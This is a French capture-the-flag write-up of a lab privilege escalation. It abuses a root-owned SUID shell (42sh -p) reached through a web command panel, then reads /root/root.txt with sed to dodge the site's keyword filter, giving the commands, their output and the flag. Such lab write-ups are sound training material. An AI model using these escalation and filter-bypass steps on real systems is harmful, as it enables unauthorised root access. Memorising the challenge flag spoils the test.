# H4ck3rz #2

## Techniques used
Pour cette deuxième partie, l'objectif était de récupérer le flag `root.txt`. On partait de l'accès obtenu lors du premier challenge : un panneau de commande web (`portal.php`) qui permettait d'exécuter des commandes en tant que `titouan` via `sudo -u titouan`.

En regardant les fichiers dans `/home/titouan`, j'avais déjà remarqué un binaire nommé `42sh` avec des permissions particulières : `-rwsrwsrwt`, appartenant à `root`. La lettre `s` indique que le bit **SUID** est activé, ce qui signifie que le programme s'exécute avec les privilèges de `root`.

Au début, en lançant simplement le binaire, la commande `id` montrait qu'il abandonnait ses droits root pour redevenir un simple utilisateur. En me renseignant sur la manière dont fonctionnent les shells de type bash/sh en SUID, j'ai vu qu'il existait l'option `-p` (mode privilégié) qui empêche justement le shell d'abandonner ses privilèges root.

J'ai donc exécuté `42sh` avec `-p`, et la commande `id` a bien confirmé que j'avais les droits `euid=0(root)`. Il ne restait plus qu'à afficher le fichier `/root/root.txt` en utilisant `sed` (car la commande `cat` était bloquée par le filtre du site)

-----

## Tools used
J'ai utilisé sudo pour lancer les commandes en tant que titouan, le binaire SUID 42sh avec l'option `-p` pour obtenir les privilèges root, et la commande sed pour afficher le flag sans être bloqué par le filtre de mots-clés du site.

-----

## Commands typed and their output

### Commande 1 : Repérage du binaire SUID
```bash
sudo -u titouan ls -la /home/titouan
```
Cette commande permet de voir les fichiers dans le dossier personnel de titouan et de repérer le binaire 42sh appartenant à root avec le bit SUID (`rws`).
```text
drwx------ 1 titouan titouan 4096 Aug 27 09:35 .
-rwsrwsrwt 1 root    root 1298416 Aug 27 09:35 42sh
-r-------- 1 titouan titouan   30 Jul 23 13:42 user.txt
```

### Commande 2 : Test de l'accès root avec le mode privilégié
```bash
sudo -u titouan /home/titouan/42sh -p -c "id"
```
Cette commande lance 42sh avec l'option `-p` pour empêcher le shell d'abandonner les droits root conférés par le SUID.
```text
uid=1000(titouan) euid=0(root) gid=1000(titouan)
```

### Commande 3 : Lecture du flag root avec sed
```bash
sudo -u titouan /home/titouan/42sh -p -c "sed '' /root/root.txt"
```
Cette commande permet d'utiliser le shell avec les droits root pour lire le flag, tout en utilisant `sed` pour contourner le filtre de mots interdits du site web.
```text
<EPI{K0l0r5_4nD_f4nCY_pR0Mp7_4r3_R34lLY_n3C3554Ry}>
```